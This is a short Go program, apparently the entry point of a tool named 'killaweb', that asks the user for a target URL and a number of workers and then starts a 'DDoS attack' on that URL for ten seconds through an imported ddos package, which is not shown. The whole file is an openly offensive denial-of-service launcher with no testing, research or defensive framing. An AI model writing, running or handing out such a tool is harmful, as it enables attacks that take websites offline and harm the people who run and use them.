package main

import (
	"fmt"
	"killaweb/ddos"
	"time"
)

func main() {
	var url string
	fmt.Println("Enter URL: ")
	fmt.Scan(&url)
	fmt.Println("Enter number of workers: ")
	var workers int
	fmt.Scan(&workers)
	d, err := ddos.New(url, workers)
	if err != nil {
		panic(err)
	}
	fmt.Println("Starting DDoS attack on ", url, "with", workers, "workers...")
	d.Run()
	time.Sleep(10 * time.Second)
	d.Stop()
	fmt.Println("DDoS attack finished on server: ", url)
}
